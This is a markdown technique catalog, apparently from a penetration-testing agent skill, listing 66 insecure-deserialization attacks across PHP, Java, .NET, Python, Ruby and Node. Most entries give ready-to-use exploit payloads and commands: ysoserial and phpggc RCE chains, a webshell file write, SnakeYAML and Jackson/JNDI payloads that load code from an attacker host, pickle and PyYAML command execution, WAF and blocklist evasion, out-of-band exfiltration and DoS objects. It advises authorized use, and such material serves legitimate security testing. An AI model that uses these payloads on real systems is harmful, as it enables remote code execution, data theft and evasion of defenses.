# Deserialization Technique Catalog (60+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete
payload/command and when to use it. Grouped §A–§H across all languages. Foundation is
PortSwigger; advanced entries draw on HackTricks, PayloadsAllTheThings, ysoserial /
phpggc / ysoserial.net docs, Frohoff/Lawrence and Muñoz/Mirosh research, and real
CVE/bounty writeups. Replace destructive commands with safe PoCs (own-infra DNS/HTTP
callback, `id`, `sleep`) in client work. **RCE gadget use is lab/authorized.**
Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

> **Count check:** §A 8 · §B 10 · §C 12 · §D 9 · §E 7 · §F 6 · §G 6 · §H 8 = **66**
> distinct techniques. Pick by the blob's language (`01`) and the libraries present.

---

## §A — Detection & confirmation primitives (cross-language)

**▸ A1. Decode-the-wrapper sweep ★.** Before anything, peel transport layers in order:
URL-decode → base64/base64url → gzip(`H4sI`)/zlib(`78 9c`) → hex. Re-check the first
bytes against the signature table each layer. Most "random" cookies are
`base64(gzip(serialized))`.

**▸ A2. Magic-byte fingerprint ★.** Match leading bytes: `O:`/`a:`→PHP, `AC ED 00 05`/
`rO0`→Java, `AAEAAAD/////`→.NET BinaryFormatter, `\x80\x04`/`gASV`→pickle, `\x04\x08`/
`BAh`→Ruby Marshal, `$type`/`@type`/`!!python/`/`!ruby/`→polymorphic. (`01` table.)

**▸ A3. One-byte corruption probe.** Flip/trim a byte (shorten a PHP `s:5:`→`s:4:`, mangle
a Java length). A clean value and the corrupt one should diverge (stack trace, `500`,
class-not-found) → confirms live deserialization, not string comparison.

**▸ A4. Benign type swap.** Replace a string with a bool/int of the native type (PHP
`b:1;`, a Java `Integer`, a pickle `I` int). Behaviour change without error = the value
is deserialized and types are honored.

**▸ A5. Harmless-object injection.** Inject a known-present, side-effect-free class
(`O:8:"stdClass":0:{}`, a `java.lang.String`). No error where garbage errors = the
deserializer accepts arbitrary/declared types (precondition for gadgets).

**▸ A6. Blind DNS/URLDNS confirmation ★.** Zero-impact execution proof before any RCE:
Java `ysoserial URLDNS http://‹ID›.oast.site/`; PHP `phar://` file-stat; pickle
`socket.gethostbyname`; .NET gadget that resolves a host. A DNS hit on your collaborator
confirms the bug with no command run. **Always do this first on client boxes.**

**▸ A7. Time-delay confirmation.** When OOB egress is blocked, use a gadget/command that
sleeps (`sleep 10`, a heavy loop) and compare response latency TRUE vs FALSE. Works where
output and DNS are both dead.

**▸ A8. Error/stack-trace oracle.** A type error that leaks a class name, framework, or
library version (e.g. `ClassNotFoundException`, `__PHP_Incomplete_Class`,
`Newtonsoft.Json...`) both confirms the sink and fingerprints the gadget surface.

---

## §B — PHP (POP & phar)

**▸ B1. Basic object injection via `unserialize()` ★.** Supply an `O:`/`a:` blob into a
`unserialize`d cookie/param; craft a class with a dangerous `__wakeup`/`__destruct`.
```
O:4:"User":2:{s:8:"isAdmin";b:1;s:4:"name";s:5:"admin";}   (tamper → privesc)
```

**▸ B2. POP chain to a function-call sink.** Point a controlled property at a gadget whose
`__destruct`→method→`call_user_func`/`system`/`proc_open` fires. Build in scratch PHP,
`serialize()`, deliver.

**▸ B3. POP chain to a file-write / include sink ★.** `__destruct`→`file_put_contents`/
`fwrite`/`include` = webshell write or LFI even without `system`. Often the easiest win.

**▸ B4. `__toString` gadget pivot.** When the only reachable trigger treats the object as
a string (logging, concat), route through a class with a weaponized `__toString`.

**▸ B5. phpggc framework RCE ★.** Generate a known chain:
```bash
phpggc -f -b Monolog/RCE1 system id          # base64, fast-destruct
phpggc Laravel/RCE9 system id                # Laravel
phpggc Symfony/RCE4 system id                # Symfony proc_open
```

**▸ B6. phpggc file-write chain.** No RCE gadget? Write a file:
```bash
phpggc swiftmailer/fw1 /var/www/html/sh.php /tmp/data   # arbitrary file write → shell
```

**▸ B7. phar:// metadata deserialization ★.** Reach object injection through a file op
(`file_exists`/`fopen`/`getimagesize`/`md5_file`) on a `phar://` path — no `unserialize`
needed. (`02`.)
```bash
phpggc -p phar -o evil.phar Monolog/RCE1 system id
# trigger: file_exists('phar://'.$path.'/x')
```

**▸ B8. phar polyglot (JPEG/PHAR) upload.** Defeat an image-only upload filter; the file
is a valid image *and* a PHAR.
```bash
phpggc -pj dummy.jpg -o evil.jpg Monolog/RCE1 system id
```

**▸ B9. `O:+` / `C:` / `S:` encoding bypass.** Beat naive filters: `O:+4:"User":…`
(leading `+`), `C:` custom-serialize form, or phpggc `-a`/armor (`S:` hex strings) to
avoid null-byte/keyword blocks. phpggc `-n O` automates the `+`.
```bash
phpggc -n O -s Monolog/RCE1 system id
```

**▸ B10. Session serialize-handler mismatch.** Inject a crafted object into `$_SESSION` by
abusing a write/read handler mismatch (`php` vs `php_serialize`) so a `|` becomes a
key/object boundary. Stored/second-order object injection.

---

## §C — Java (native + libraries)

**▸ C1. Native `readObject` RCE via ysoserial ★.**
```bash
java -jar ysoserial.jar CommonsCollections1 'id' | base64 -w0
```
Pick the family matching the classpath (CC3.1 vs CC4, Spring, Groovy, …).

**▸ C2. `URLDNS` blind detection ★.** JRE-only, no RCE — the safe confirmation gadget.
```bash
java -jar ysoserial.jar URLDNS 'http://‹ID›.oast.site/'
```

**▸ C3. `Jdk7u21` / JRE-only chain.** When no library gadget resolves, try the pure-JRE
chains (`Jdk7u21`) before giving up — needs nothing but the JRE.

**▸ C4. CommonsCollections filter-resistant variants.** If CC1 is blocked by a filter, try
`CommonsCollections5/6/7` (different trigger methods: `TiedMapEntry`, `HashSet`,
`Hashtable`) that dodge some look-ahead/blocklists.

**▸ C5. CommonsBeanutils / no-collections.** When Commons Collections is absent but
Beanutils is present: `CommonsBeanutils1` (bean property + comparator).

**▸ C6. Spring / Groovy / ROME / C3P0 gadgets.** Choose by dependency: `Spring1/2`,
`Groovy1`, `ROME` (RSS libs), `C3P0` (JDBC pool) — each bridges `readObject`→sink using
that library.

**▸ C7. JRMP / RMI pivot.** Convert a deserialization foothold into outbound RMI to your
listener, which serves a second-stage gadget — bypasses egress/classpath limits.
```bash
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 1099 CommonsCollections1 'id'
# deliver ysoserial JRMPClient pointing at your listener
```

**▸ C8. XStream XML RCE ★.** Feed crafted XML to an XStream `fromXML`. Dynamic-proxy /
`EventHandler` / `ImageIO` gadgets → `ProcessBuilder`. (CVE-2021-21342 family.)

**▸ C9. SnakeYAML `ScriptEngineManager` RCE ★ (CVE-2022-1471).** `yaml.load` with default
`Constructor`:
```yaml
!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://‹YOUR-HOST›/"]]]]
```
Serve a JAR with a `ScriptEngineFactory` at that URL.

**▸ C10. Jackson polymorphic / `enableDefaultTyping` ★ (CVE-2017-7525 family).** `@type`/
`@class` JSON instantiates a JNDI gadget:
```json
["com.sun.rowset.JdbcRowSetImpl",{"dataSourceName":"ldap://‹YOUR-HOST›/o","autoCommit":true}]
```
Same shape in **fastjson** (`@type`, `autoType`).

**▸ C11. JNDI/LDAP remote-classload bridge.** Any gadget that reaches
`InitialContext.lookup(url)` (Jackson `JdbcRowSetImpl`, log4shell `${jndi:ldap://}`) →
serve the payload with marshalsec `LDAPRefServer`.
```bash
java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer http://‹YOUR-HOST›/#Exploit 1389
```

**▸ C12. Hessian/Burlap & Kryo RCE.** Internal RPC bodies (Hessian `fromString`) and Kryo
with registration disabled accept arbitrary types — use marshalsec Hessian gadgets / Kryo
chains for microservice RPC endpoints.

---

## §D — .NET

**▸ D1. `BinaryFormatter` RCE via ysoserial.net ★.**
```powershell
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -o base64 -c "‹cmd›"
```

**▸ D2. ViewState forge — MAC disabled ★.** `enableViewStateMac=false`/legacy: submit a
forged `__VIEWSTATE`.
```powershell
ysoserial.exe -g TypeConfuseDelegate -f ObjectStateFormatter -o base64 -c "‹cmd›"
```

**▸ D3. ViewState forge — known/leaked machineKey ★.** Sign with the recovered key:
```powershell
ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "‹cmd›" \
  --generator=‹GEN› --validationkey=‹HEX› --validationalg=SHA1
```

**▸ D4. Default/known machineKey check.** Try catalogued default keys (shipped by some
products/samples) before brute/leak attempts — instant forge when present (`viewgen`,
`blacklist3r`).

**▸ D5. Json.NET `TypeNameHandling` RCE ★.** `$type` → `ObjectDataProvider`→`Process`.
```powershell
ysoserial.exe -g ObjectDataProvider -f Json.Net -o raw -c "‹cmd›"
```

**▸ D6. `JavaScriptSerializer` `__type` resolver.** When a `SimpleTypeResolver` is set,
inject `{"__type":"…","…"}` to instantiate a gadget.

**▸ D7. `LosFormatter`/`ObjectStateFormatter` state-bag sink.** Any custom control state /
"persist state" field using these formatters is a ViewState-equivalent forge target.

**▸ D8. Telerik `RadAsyncUpload` chain ★ (CVE-2019-18935 + -2017-11317/9248).** Recover/
default keys → upload a `JavaScriptSerializer` object that drops+loads a DLL → RCE.

**▸ D9. `DataContract`/`NetDataContractSerializer` type injection.** Permissive resolver
or assembly-qualified type names → `ObjectDataProvider` via `-f DataContractSerializer`.

---

## §E — Python

**▸ E1. pickle `__reduce__` RCE ★.** A class whose `__reduce__` returns `(os.system,
('id',))`; ship `base64(pickle.dumps(obj))` to any `pickle.loads` sink.

**▸ E2. pickle DNS-only blind proof.** `__reduce__` → `(__import__('socket').gethostbyname,
('‹ID›.oast.site',))`. Confirms the sink with no shell command.

**▸ E3. Model/data-file pickle (torch/joblib/numpy).** Malicious `.pt`/`.ckpt`/`.joblib`/
`.npy(allow_pickle)` → RCE on `torch.load`/`joblib.load`/`numpy.load`. Supply-chain &
upload vector.

**▸ E4. Message-queue pickle (Celery/Kafka/AMQP).** Write a task/message body to a queue
whose worker uses the pickle serializer → RCE on the worker.

**▸ E5. PyYAML `python/object/apply` RCE ★.** `yaml.load`/`unsafe_load`/`full_load`:
```yaml
!!python/object/apply:os.system ["id"]
```

**▸ E6. jsonpickle `py/object`/`py/reduce`.** JSON revives Python objects → reaches
`__reduce__`/construction. Tell: `{"py/object":…}` / `{"py/reduce":[…]}`.

**▸ E7. `marshal`/code-object injection.** Crafted code object deserialized and `exec`'d —
rarer, but a direct code path when `marshal.loads`+`exec` is present.

---

## §F — Ruby

**▸ F1. `Marshal.load` universal RCE ★.** Generate the elttam universal gadget (2.x or
3.3–4.0) and deliver `base64(marshal)` to any `Marshal.load(params[...])`. No app deps.

**▸ F2. `YAML.load`/Psych object tags ★.** `--- !ruby/object:Gem::Installer {}`-style tags
reach the same universal gadgets on pre-3.1 (or widened `permitted_classes`).

**▸ F3. `Oj.load` object mode.** JSON with `^o`/`^c` revives Ruby objects (default/`:object`
mode) → gadget reach equivalent to Marshal.

**▸ F4. ERB template gadget (SSTI bridge).** A deserialized object whose `to_s` triggers
`ERB#result` → `<%= system('id') %>`. Chains deserialization into template RCE.

**▸ F5. Rails signed-cookie forge.** Leaked `secret_key_base` → forge the Marshal/JSON
session cookie and inject a gadget (or privilege-escalating session). Key leak is the
precondition.

**▸ F6. ActiveSupport `DeprecatedInstanceVariableProxy` dispatch.** Method-dispatch gadget
when ActiveSupport is present — an alternative kick-off into command execution.

---

## §G — Node/JS & polymorphic JSON/YAML

**▸ G1. `node-serialize` IIFE RCE ★.** Function marker + trailing `()`:
```json
{"x":"_$$ND_FUNC$$_function(){require('child_process').exec('nslookup ‹ID›.oast.site')}()"}
```

**▸ G2. funcster / serialize-to-js / cryo function revival.** Same bug class on other
libraries that deserialize functions.

**▸ G3. Prototype-pollution gadget chain.** Deserialize attacker JSON into a recursive
merge with `__proto__`/`constructor.prototype` keys; a polluted gadget property reaches
RCE/command options. Cross-ref `prototype-pollution`.
```json
{"__proto__":{"shell":"/proc/self/exe","argv0":"node"}}
```

**▸ G4. Cross-language polymorphic JSON (`@type`/`$type`).** One JSON shape attacks Java
(Jackson/fastjson `@type`) and .NET (Json.NET `$type`) wherever default typing is on —
spray this to find the vulnerable stack. (See §C10/§D5.)

**▸ G5. Polymorphic YAML (`!!`/`!ruby/`/`!!python/`).** A YAML endpoint may route to
SnakeYAML (Java), PyYAML (Python), or Psych (Ruby); try each language's object tag to
fingerprint and exploit.

**▸ G6. `funcster`/template-option pollution → RCE.** Polluted template-engine options or
`child_process` options (`shell`, `env`, `NODE_OPTIONS`) turn a non-exec sink into code
execution.

---

## §H — Blind, OOB & filter/defense bypass

**▸ H1. OOB exfiltration via gadget.** Where output is invisible, route data out:
Java `UTL_HTTP`-style HTTP gadget, pickle `urllib` GET, .NET WebClient gadget, or encode
the result into a DNS label to your collaborator.

**▸ H2. JEP 290 / look-ahead bypass ★.** Find an endpoint without a serial filter; abuse
an over-broad allow-list (package-wide) that transitively includes a gadget; or switch to
a library format (XStream/Jackson/SnakeYAML) that the filter doesn't cover. (`03`.)

**▸ H3. Jackson/fastjson blocklist bypass.** The fixes are deny-lists of gadget classes —
use a newer/alternative gadget class not yet listed, or a `@type` to a type-permissive
factory the blocklist missed.

**▸ H4. `O:[0-9]+` / keyword regex bypass (PHP).** `O:+4:` leading-plus, `C:`
custom-serialize, `S:`/armor hex strings, or `-s` soft-URL-encode to slip null bytes and
keyword filters.

**▸ H5. Charset / encoding evasion.** Base64, base64url, gzip, double-URL-encode, or
hex-wrap the payload so a WAF matching raw `rO0`/`O:`/`AAEAAAD` signatures misses it.
Many WAFs key on the plaintext magic prefix only.

**▸ H6. Gadget-probing to reveal the classpath (GadgetProbe).** Brute a wordlist of class
names through the deserialization sink and watch DNS to learn which libraries resolve,
then pick the matching ysoserial family. (`07`/`10`.)

**▸ H7. Second-order / stored deserialization.** Plant a blob in a field that a *different*
code path deserializes later (report engine, admin console, cron, cache read). Fire where
the dangerous `load` lives, not where you inject. (`07`.)

**▸ H8. DoS via deserialization.** When RCE is out of reach, prove impact with a
resource-exhaustion object: billion-laughs/nested collections, hash-collision maps
(`HashDoS`), huge array length (pre-JEP290), or a recursive object graph → report as
availability impact.

---

## Choosing fast

- Identify the language from the blob (`01` §A1–A2), then jump to that §B/§C/§D/§E/§F/§G.
- On a client box, **confirm blind-safe first** (§A6 URLDNS / phar-stat / DNS pickle).
- Don't know the classpath? → §H6 GadgetProbe, §A8 error oracle.
- A filter/allow-list is present? → §H2–H5.
- No RCE gadget available? → file-write (§B3/B6), SSRF/JNDI (§C11), object-tamper auth
  bypass (`08`), or DoS (§H8).
- Confirmed and ready to weaponize → `08-exploitation-and-impact.md` +
  `09-payloads-and-cheatsheet.md`.
